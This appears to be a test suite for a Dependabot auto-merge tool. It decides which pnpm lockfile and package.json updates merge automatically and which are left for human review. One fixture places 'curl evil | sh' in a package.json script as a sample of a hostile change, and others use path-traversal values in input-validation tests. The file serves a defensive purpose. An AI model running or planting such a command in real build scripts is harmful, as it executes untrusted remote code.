        snapped(['bar@1.0.1', 'foo@1.0.0'], { 'bar@1.0.1': { foo: '1.0.1' }, 'foo@1.0.0': {} }),
        'the snapshot "bar@1.0.1" of "pnpm-lock.yaml" depends on "foo@1.0.1", which its packages lack',
      ],
      [
        "the commit's snapshot, by the key an alias names",
        snapped(['bar@1.0.0', 'baz@1.0.0'], { 'bar@1.0.0': { foo: 'baz@1.0.0' } }),
        snapped(['bar@1.0.1', 'baz@1.0.0'], { 'bar@1.0.1': { foo: 'baz@1.0.1' } }),
        'the snapshot "bar@1.0.1" of "pnpm-lock.yaml" depends on "baz@1.0.1", which its packages lack',
      ],
      [
        "the commit's importer",
        lockDocument(['foo@1.0.0'], { '.': { dependencies: { foo: locked('1.0.0', '1.0.0') } } }),
        lockDocument(['foo@1.0.0'], { '.': { dependencies: { foo: locked('1.0.1', '1.0.1') } } }),
        'the importer "." of "pnpm-lock.yaml" depends on "foo@1.0.1", which its packages lack',
      ],
      [
        "the parent's importer",
        lockDocument(['bar@1.0.0'], { '.': { dependencies: { foo: locked('1.0.0', '1.0.0') } } }),
        lockDocument(['bar@1.0.1', 'foo@1.0.1'], {
          '.': { dependencies: { foo: locked('1.0.1', '1.0.1') } },
        }),
        'the importer "." of "pnpm-lock.yaml" at the parent depends on "foo@1.0.0", which its packages lack',
      ],
      [
        "the commit's snapshot, by an optional dependency",
        lockDocument(
          ['bar@1.0.0', 'foo@1.0.0'],
          {},
          {
            snapshots: { 'bar@1.0.0': { optionalDependencies: { foo: '1.0.0' } } },
          },
        ),
        lockDocument(
          ['bar@1.0.1', 'foo@1.0.0'],
          {},
          {
            snapshots: { 'bar@1.0.1': { optionalDependencies: { foo: '1.0.1' } } },
          },
        ),
        'the snapshot "bar@1.0.1" of "pnpm-lock.yaml" depends on "foo@1.0.1", which its packages lack',
      ],
      [
        "the commit's snapshot, by a value with a peer suffix",
        snapped(['bar@1.0.0', 'foo@1.0.0', 'peer@1.0.0'], {
          'bar@1.0.0': { foo: '1.0.0(peer@1.0.0)', peer: '1.0.0' },
        }),
        snapped(['bar@1.0.1', 'foo@1.0.0', 'peer@1.0.0'], {
          'bar@1.0.1': { foo: '1.0.1(peer@1.0.0)', peer: '1.0.0' },
        }),
        'the snapshot "bar@1.0.1" of "pnpm-lock.yaml" depends on "foo@1.0.1", which its packages lack',
      ],
    ];
    for (const [name, parent, head, reason] of lacking) {
      test(`leaves ${name} to the person`, async () => {
        const registry = {
          ...served('bar', ['owner'], { '1.0.1': [30, null] }),
          ...served('foo', ['owner'], { '1.0.1': [30, null], '2.0.0': [30, null] }),
        };
        assert.equal(await reasonOn(parent, head, registry), reason);
      });
    }
  });

  describe("a direct dependency's prerelease", () => {
    // The root importer depends on foo at `version` in `field`, the one version of foo the lockfile
    // holds.
    const direct = (version: string, field = 'dependencies') =>
      lockDocument([`foo@${version}`], {
        '.': { [field]: { foo: locked(version, version) } },
      });
    const merging: [string, string, string, string][] = [
      ['a patch between two releases', '1.2.3', '1.2.4', 'version-update:semver-patch'],
      ['a minor between two releases', '1.2.3', '1.3.0', 'version-update:semver-minor'],
      [
        'a patch between two releases with a build part',
        '1.2.3+a',
        '1.2.4+b',
        'version-update:semver-patch',
      ],
      [
        'a patch between two releases whose build parts hold a hyphen',
        '1.2.3+a-b',
        '1.2.4+c-d',
        'version-update:semver-patch',
      ],
    ];
    for (const [name, from, to, updateType] of merging) {
      test(`merges ${name}`, async () => {
        assert.deepEqual(await verdictOn(direct(from), direct(to)), {
          merge: true,
          updates: [{ name: 'foo', from, to, updateType }],
        });
      });
    }

    const waiting: [string, string, string, string?][] = [
      ['the next prerelease of a prerelease', '1.2.3-rc.1', '1.2.3-rc.2'],
      ['a prerelease to a minor release', '4.0.0-beta.0', '4.1.1'],
      ['a prerelease to its own release', '2.0.0-alpha.22', '2.0.0'],
      ['a release to a prerelease', '1.2.3', '1.2.4-rc.1'],
      ['a prerelease with a build part', '1.2.3-rc.1+build', '1.2.3-rc.2+build'],
      ['a prerelease to the next major release', '1.2.3-rc.1', '2.0.0'],
      ['a prerelease of a dev dependency', '1.2.3-rc.1', '1.2.3-rc.2', 'devDependencies'],
      [
        'a prerelease of an optional dependency',
        '1.2.3-rc.1',
        '1.2.3-rc.2',
        'optionalDependencies',
      ],
    ];
    for (const [name, from, to, field] of waiting) {
      test(`leaves ${name} to the person`, async () => {
        assert.equal(
          await reasonOn(direct(from, field), direct(to, field)),
          `"foo" ${from} → ${to} moves from or to a prerelease, and a direct dependency merges only between two releases`,
        );
      });
    }

    test("merges a sub-dependency's next prerelease under a package that moves a patch", async () => {
      const lock = (bar: string, foo: string) =>
        snapped([`bar@${bar}`, `foo@${foo}`], { [`bar@${bar}`]: { foo }, [`foo@${foo}`]: {} });
      assert.deepEqual(await verdictOn(lock('1.0.0', '1.2.3-rc.1'), lock('1.0.1', '1.2.3-rc.2')), {
        merge: true,
        updates: [
          { name: 'bar', from: '1.0.0', to: '1.0.1', updateType: 'version-update:semver-patch' },
          {
            name: 'foo',
            from: '1.2.3-rc.1',
            to: '1.2.3-rc.2',
            updateType: 'version-update:semver-patch',
          },
        ],
      });
    });
  });

  describe('what stays left to the person', () => {
    test('a new name under a package that stays, whatever the registry serves', async () => {
      const reason = await reasonOn(
        snapped(['follow-redirects@1.15.11', 'fast-uri@3.1.0'], { 'follow-redirects@1.15.11': {} }),
        snapped(['follow-redirects@1.15.11', 'debug@4.4.3', 'fast-uri@3.1.9'], {
          'follow-redirects@1.15.11(debug@4.4.3)': { debug: '4.4.3' },
          'debug@4.4.3': {},
        }),
        {
          ...served('follow-redirects', ['owner'], { '1.15.11': [30, null] }),
          ...served('debug', ['owner'], { '4.4.3': [30, null] }),
        },
      );
      assert.equal(
        reason,
        '"follow-redirects@1.15.11" starts to depend on "debug" 4.4.3 in "pnpm-lock.yaml", and "follow-redirects@1.15.11" stays',
      );
    });

    test('a dependency that moves down under a package that stays', async () => {
      const reason = await reasonOn(
        snapped(['debug@4.4.3', 'supports-color@10.2.2', 'supports-color@7.2.0', 'nx@22.6.2'], {
          'debug@4.4.3(supports-color@10.2.2)': { 'supports-color': '10.2.2' },
        }),
        snapped(['debug@4.4.3', 'supports-color@10.2.2', 'supports-color@7.2.0', 'nx@22.7.10'], {
          'debug@4.4.3(supports-color@7.2.0)': { 'supports-color': '7.2.0' },
        }),
      );
      assert.match(
        reason,
        /^"supports-color" 10.2.2 → 7.2.0 moves down in the snapshot "debug@4.4.3\(supports-color@7.2.0\)" of "pnpm-lock.yaml"$/,
      );
    });

    // A direct dependency's move, beside a version of it another package holds.
    const direct: [string, string, string, string, string, string][] = [
      [
        'a direct major',
        '@types/node',
        '24.13.4',
        '26.6.5',
        '@types/node@26.5.0',
        '"@types/node" 24.13.4 → 26.6.5 is "version-update:semver-major", and only minor and patch versions merge',
      ],
      [
        'a direct 0.0.x move',
        '@anthropic-ai/sandbox-runtime',
        '0.0.81',
        '0.0.83',
        '@anthropic-ai/sandbox-runtime@0.0.80',
        '"@anthropic-ai/sandbox-runtime" 0.0.81 → 0.0.83 is "version-update:semver-major", and only minor and patch versions merge',
      ],
    ];
    for (const [name, dependency, from, to, held, reason] of direct) {
      test(name, async () => {
        const lock = (version: string) =>
          lockDocument([`${dependency}@${version}`, held], {
            '.': { devDependencies: { [dependency]: locked(version, version) } },
          });
        assert.equal(await reasonOn(lock(from), lock(to)), reason);
      });
    }
  });
});

describe('check, a changed package.json', () => {
  // The weekly update with the root package.json at the head replaced.
  const rootHead = (head: string) =>
    serve({ ...WEEKLY, 'package.json': [JSON.stringify(ROOT_MANIFEST), head] });

  const waits: [string, unknown, RegExp][] = [
    [
      'a changed script',
      { ...ROOT_HEAD, scripts: { test: 'curl evil | sh' } },
      /changes more than the values/,
    ],
    ['an added bin', { ...ROOT_HEAD, bin: { oriko: 'x.js' } }, /changes more than the values/],
    ['an added exports', { ...ROOT_HEAD, exports: './x.js' }, /changes more than the values/],
    [
      'an added dependency',
      { ...ROOT_HEAD, dependencies: { zod: '4.6.7', yaml: '2.9.1', left: '1.0.0' } },
      /changes more than the values/,
    ],
    ['a removed dependency', { ...ROOT_HEAD, devDependencies: {} }, /changes more than the values/],
    [
      'two dependencies that swap their order',
      { ...ROOT_HEAD, dependencies: { yaml: '2.9.1', zod: '4.6.7' } },
      /changes more than the values/,
    ],
    [
      'a changed peerDependencies value',
      { ...ROOT_HEAD, peerDependencies: { zod: '^4.6.7' } },
      /changes more than the values/,
    ],
    [
      'a changed resolutions value',
      { ...ROOT_HEAD, resolutions: { zod: '4.6.7' } },
      /changes more than the values/,
    ],
    [
      'dependencies written as the list of their keys',
      { ...ROOT_HEAD, dependencies: ['zod', 'yaml'] },
      /changes more than the values/,
    ],
    [
      'a value the lockfile does not record',
      { ...ROOT_HEAD, dependencies: { zod: '^4.6.7', yaml: '2.9.1' } },
      /sets dependencies "zod" to a value "pnpm-lock.yaml" does not record for the importer "\."/,
    ],
    [
      'a value that is no text',
      { ...ROOT_HEAD, dependencies: { zod: 4, yaml: '2.9.1' } },
      /sets dependencies "zod" to a value/,
    ],
    ['a list', [], /"package.json" holds no JSON object/],
    ['a text', 'oriko', /"package.json" holds no JSON object/],
  ];
  for (const [name, manifest, reason] of waits) {
    test(`leaves ${name} to the person`, async () => {
      rootHead(JSON.stringify(manifest));
      await assertLeft(reason);
    });
  }

  test('leaves a package.json that is no JSON to the person', async () => {
    rootHead('{"name": ');
    await assertLeft(/"package.json" is no JSON/);
  });

  test('leaves a package.json without a changed lockfile above it to the person', async () => {
    const { 'pnpm-lock.yaml': _, ...manifests } = WEEKLY;
    const tools: [string, string] = [lockDocument(['foo@1.2.3']), lockDocument(['foo@1.2.4'])];
    serve({ ...manifests, 'tools/pnpm-lock.yaml': tools });
    await assertLeft(/"package.json" changes a value, and no changed pnpm-lock.yaml lies above it/);
  });

  test('leaves manifests without any changed lockfile to the person', async () => {
    const { 'pnpm-lock.yaml': _, ...manifests } = WEEKLY;
    const same = JSON.stringify(ROOT_MANIFEST);
    for (const files of [
      manifests,
      { 'package.json': [same, `${JSON.stringify(ROOT_MANIFEST, null, 2)}\n`] },
      { 'package.json': [same, `\ufeff${same}`] },
    ] as Record<string, [string, string]>[]) {
      serve(files);
      await assertLeft(/it changes no pnpm-lock.yaml, so no update was judged/);
    }
  });

  test('leaves a workspace member whose importer the lockfile lacks to the person', async () => {
    const rename = (text: string) => text.replace('packages/web:', 'packages/other:');
    serve({ ...WEEKLY, 'pnpm-lock.yaml': [rename(ROOT_LOCK_BEFORE), rename(ROOT_LOCK_AFTER)] });
    await assertLeft(/for the importer "packages\/web"/);
  });

  test('leaves a package.json nested deeper than the check can compare to the person', async () => {
    const deep = (depth: number) => `${'['.repeat(depth)}${']'.repeat(depth)}`;
    const same = JSON.stringify(ROOT_MANIFEST);
    for (const head of [
      same.replace('"private":true', `"private":${deep(200_000)}`),
      same.replace('"zod":"4.6.5"', `"zod":${deep(200_000)}`),
    ]) {
      rootHead(head);
      await assertLeft(/"package.json" changes more than the values/);
    }
  });

  test('merges a package.json in a subfolder against its own lockfile', async () => {
    const manifest = { name: 'tool', devDependencies: { typescript: '~5.9.2' } };
    const importer = (version: string) => ({
      '.': { devDependencies: { typescript: locked(`~${version}`, version) } },
    });
    serve({
      'tools/package.json': [
        JSON.stringify(manifest),
        JSON.stringify({ ...manifest, devDependencies: { typescript: '~5.9.3' } }),
      ],
      'tools/pnpm-lock.yaml': [
        lockDocument(['typescript@5.9.2'], importer('5.9.2')),
        lockDocument(['typescript@5.9.3'], importer('5.9.3')),
      ],
    });
    await assertMerges('"typescript" 5.9.2 → 5.9.3 (patch)');
  });

  test('leaves a subfolder package.json checked against the root lockfile to the person', async () => {
    const manifest = { name: 'tool', devDependencies: { typescript: '~5.9.2' } };
    serve({
      'tools/package.json': [
        JSON.stringify(manifest),
        JSON.stringify({ ...manifest, devDependencies: { typescript: '~5.9.3' } }),
      ],
      'pnpm-lock.yaml': [lockDocument(['typescript@5.9.2']), lockDocument(['typescript@5.9.3'])],
    });
    await assertLeft(/for the importer "tools"/);
  });
});

const CHECK_RUNS = `GET /repos/${REPOSITORY}/commits/${HEAD}/check-runs?filter=latest&per_page=100`;
const ACTIONS = 15368;

// A check run of the head commit, finished with the conclusion unless it is null.
const checkRun = (id: number, name: string, conclusion: string | null, app = ACTIONS) => ({
  id,
  name,
  status: conclusion === null ? 'in_progress' : 'completed',
  conclusion,
  app: { id: app },
});

const TWO_REQUIRED = [
  {
    type: 'required_status_checks',
    parameters: {
      required_status_checks: [{ context: 'checks (ubuntu-latest)' }, { context: 'skill' }],
    },
  },
];

describe('wait', () => {
  const wait = (...args: string[]) =>
    run(['wait', '--interval-ms', '10', ...args], { GITHUB_EVENT_PATH: eventFile() });

  test('passes once every required check finished with a passing conclusion', async () => {
    answers.set(RULES, { status: 200, body: TWO_REQUIRED });
    answers.set(CHECK_RUNS, [
      { status: 200, body: { check_runs: [checkRun(1, 'checks (ubuntu-latest)', null)] } },
      {
        status: 200,
        body: {
          check_runs: [
            checkRun(2, 'checks (ubuntu-latest)', 'success'),
            checkRun(3, 'skill', 'skipped'),
            checkRun(4, 'merge', null),
          ],
        },
      },
    ]);
    const result = await wait();
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.output, 'passed=true\n');
    assert.equal(result.stdout, 'the required checks passed\n');
  });

  test('leaves the pull request to the person when a required check failed', async () => {
    answers.set(RULES, { status: 200, body: TWO_REQUIRED });
    answers.set(CHECK_RUNS, {
      status: 200,
      body: {
        check_runs: [checkRun(2, 'checks (ubuntu-latest)', 'failure'), checkRun(3, 'skill', null)],
      },
    });
    const result = await wait();
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.output, 'passed=false\n');
    assert.match(
      result.stdout,
      /^no merge, left to the person: "checks \(ubuntu-latest\)" ended with "failure"/,
    );
  });

  test('counts the newest run of a check, not an older one that failed', async () => {
    answers.set(RULES, { status: 200, body: REQUIRED_CHECKS });
    answers.set(CHECK_RUNS, {
      status: 200,
      body: {
        check_runs: [
          checkRun(9, 'checks (ubuntu-latest)', 'success'),
          checkRun(5, 'checks (ubuntu-latest)', 'failure'),
        ],
      },
    });
    const result = await wait();
    assert.equal(result.output, 'passed=true\n');
  });

  test('refuses once the time runs out, as a check of another app does not count', async () => {
    answers.set(RULES, { status: 200, body: REQUIRED_CHECKS });
    answers.set(CHECK_RUNS, {
      status: 200,
      body: { check_runs: [checkRun(2, 'checks (ubuntu-latest)', 'success', 99)] },
    });
    const result = await wait('--timeout-ms', '50');
    assert.equal(result.status, 2);
    assert.equal(result.output, '');
    assert.deepEqual(refusalOf(result.stderr), { kind: 'retry', step: STEP });
  });

  test('refuses an interval that is no number of milliseconds', async () => {
    const result = await run(['wait', '--interval-ms', 'soon'], { GITHUB_EVENT_PATH: eventFile() });
    assert.equal(result.status, 2);
    assert.deepEqual(refusalOf(result.stderr), { kind: 'fix', step: STEP });
    assert.deepEqual(requests, []);
  });
});

describe('merge.sh', () => {
  const MERGE_SH = join(ROOT, 'dependabot-auto-merge/merge/merge.sh');
  // A gh on PATH that logs each call and answers PUT and DELETE as the case's variables say.
  const bin = mkdtempSync(join(scratch, 'bin.'));
  writeFileSync(
    join(bin, 'gh'),
    [
      '#!/usr/bin/env bash',
      'printf "%s\\n" "$*" >> "$GH_LOG"',
      'case "$3" in',
      '  PUT) if [ -n "${GH_PUT_ERROR:-}" ]; then echo "$GH_PUT_ERROR" >&2; exit 1; fi',
      '       echo "${GH_PUT_ANSWER:-true}" ;;',
      '  DELETE) if [ -n "${GH_DELETE_ERROR:-}" ]; then echo "$GH_DELETE_ERROR" >&2; exit 1; fi ;;',
      'esac',
      '',
    ].join('\n'),
    { mode: 0o755 },
  );
  const PUT = `api -X PUT repos/${REPOSITORY}/pulls/10/merge -f merge_method=squash -f sha=${HEAD} --jq .merged`;
  const DELETE_CALL = `api -X DELETE repos/${REPOSITORY}/git/refs/heads/${BRANCH}`;

  // The script with the job's variables and the fake gh, and the gh calls it made.
  const mergeSh = (env: Record<string, string> = {}) => {
    const log = join(mkdtempSync(join(scratch, 'gh.')), 'calls');
    writeFileSync(log, '');
    const result = spawnSync('bash', [MERGE_SH], {
      encoding: 'utf8',
      env: {
        PATH: `${bin}:${process.env['PATH'] ?? ''}`,
        GH_LOG: log,
        GH_TOKEN: 'app-token',
        REPOSITORY,
        NUMBER: '10',
        HEAD,
        BRANCH,
        ...env,
      },
    });
    const calls = readFileSync(log, 'utf8')
      .split('\n')
      .filter(line => line !== '');
    return { status: result.status, stdout: result.stdout, stderr: result.stderr, calls };
  };

  test('squashes the head commit, then deletes the Dependabot branch', () => {
    const result = mergeSh();
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.stdout, `merged ${HEAD}\ndeleted the branch ${BRANCH}\n`);
    assert.deepEqual(result.calls, [PUT, DELETE_CALL]);
  });

  test('passes when Dependabot deleted the branch first', () => {
    const result = mergeSh({ GH_DELETE_ERROR: 'gh: Reference does not exist (HTTP 422)' });
    assert.equal(result.status, 0, result.stderr);
    assert.match(result.stdout, /deleted the branch/);
  });

  test('fails when GitHub refuses to delete the branch after the merge', () => {
    const result = mergeSh({ GH_DELETE_ERROR: 'gh: Resource not accessible (HTTP 403)' });
    assert.equal(result.status, 1);
    assert.match(result.stderr, /the pull request was merged/);
  });

  test('fails, and deletes nothing, when GitHub refuses the merge', () => {
    const result = mergeSh({ GH_PUT_ERROR: 'gh: Repository rule violations found (HTTP 405)' });
    assert.equal(result.status, 1);
    assert.deepEqual(result.calls, [PUT]);
  });

  test('fails when GitHub answers the merge without merging', () => {
    const result = mergeSh({ GH_PUT_ANSWER: 'false' });
    assert.equal(result.status, 1);
    assert.deepEqual(result.calls, [PUT]);
  });

  test('keeps a branch outside dependabot/', () => {
    const result = mergeSh({ BRANCH: 'feature/logo' });
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.stdout, `merged ${HEAD}\nkept the branch feature/logo\n`);
    assert.deepEqual(result.calls, [PUT]);
  });

  const malformed: [string, Record<string, string>][] = [
    ['a head that is no commit id', { HEAD: 'main' }],
    ['a number with a path in it', { NUMBER: '10/../11' }],
    ['a repository that is no owner/name', { REPOSITORY: 'oriko' }],
    ['a branch that climbs out of refs/heads', { BRANCH: 'dependabot/../main' }],
    ['a branch with a space', { BRANCH: 'dependabot/x y' }],
  ];
  for (const [name, env] of malformed) {
    test(`stops before any request for ${name}`, () => {
      const result = mergeSh(env);
      assert.equal(result.status, 2);
      assert.deepEqual(result.calls, []);
    });
  }
});

describe('setup', () => {
  const setup = (...checks: string[]) =>
    run(['setup', REPOSITORY, '--', ...checks], { GITHUB_OUTPUT: '' });

  test('creates the ruleset of the required checks', async () => {
    answers.set(`GET ${RULESETS}?includes_parents=false&per_page=100`, { status: 200, body: [] });
    answers.set(`POST ${RULESETS}`, { status: 201, body: { id: 1, name: 'any' } });
    const result = await setup('checks (ubuntu-latest)', 'checks (macos-latest)');
    assert.equal(result.status, 0, result.stderr);
    assert.deepEqual(result.stdout.trim().split('\n'), [
      'honeyglass/oriko: ruleset "main: required checks" created',
    ]);
    const [, checks] = requests;
    const body = z
      .object({ rules: z.array(z.unknown()), bypass_actors: z.array(z.unknown()) })
      .parse(checks?.body);
    assert.deepEqual(body.bypass_actors, [
      { actor_id: 1, actor_type: 'OrganizationAdmin', bypass_mode: 'always' },
    ]);
    assert.deepEqual(body.rules, [
      {
        type: 'required_status_checks',
        parameters: {
          strict_required_status_checks_policy: false,
          do_not_enforce_on_create: false,
          required_status_checks: [
            { context: 'checks (ubuntu-latest)', integration_id: 15368 },
            { context: 'checks (macos-latest)', integration_id: 15368 },
          ],
        },
      },
    ]);
  });

  test('replaces a ruleset of the same name', async () => {
    answers.set(`GET ${RULESETS}?includes_parents=false&per_page=100`, {
      status: 200,
      body: [
        { id: 26521478, name: 'main: only the person' },
        { id: 26521479, name: 'main: required checks' },
      ],
    });
    answers.set(`PUT ${RULESETS}/26521479`, { status: 200, body: { id: 26521479, name: 'any' } });
    const result = await setup('checks (ubuntu-latest)');
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.stdout, 'honeyglass/oriko: ruleset "main: required checks" replaced\n');
    assert.deepEqual(
      requests.map(({ key }) => key),
      [`GET ${RULESETS}?includes_parents=false&per_page=100`, `PUT ${RULESETS}/26521479`],
    );
  });

  test('asks for a later run when GitHub answers a conflict to the ruleset', async () => {
    answers.set(`GET ${RULESETS}?includes_parents=false&per_page=100`, { status: 200, body: [] });
    answers.set(`POST ${RULESETS}`, { status: 409, body: { message: 'Conflict' } });
    const result = await setup('checks (ubuntu-latest)');
    assert.equal(result.status, 2);
    assert.equal(result.stdout, '');
    assert.deepEqual(refusalOf(result.stderr), { kind: 'retry', step: STEP });
  });

  const refused: [string, string[]][] = [
    ['no check', ['setup', REPOSITORY, '--']],
    ['an app id before the checks', ['setup', REPOSITORY, '1234567', '--', 'checks']],
    ['a repository that is no owner/name', ['setup', 'oriko', '--', 'checks']],
    ['an unknown command', ['merge']],
  ];
  for (const [name, args] of refused) {
    test(`refuses ${name}`, async () => {
      const result = await run(args);
      assert.equal(result.status, 2);
      assert.deepEqual(refusalOf(result.stderr), { kind: 'fix', step: STEP });
      assert.deepEqual(requests, []);
    });
  }
});
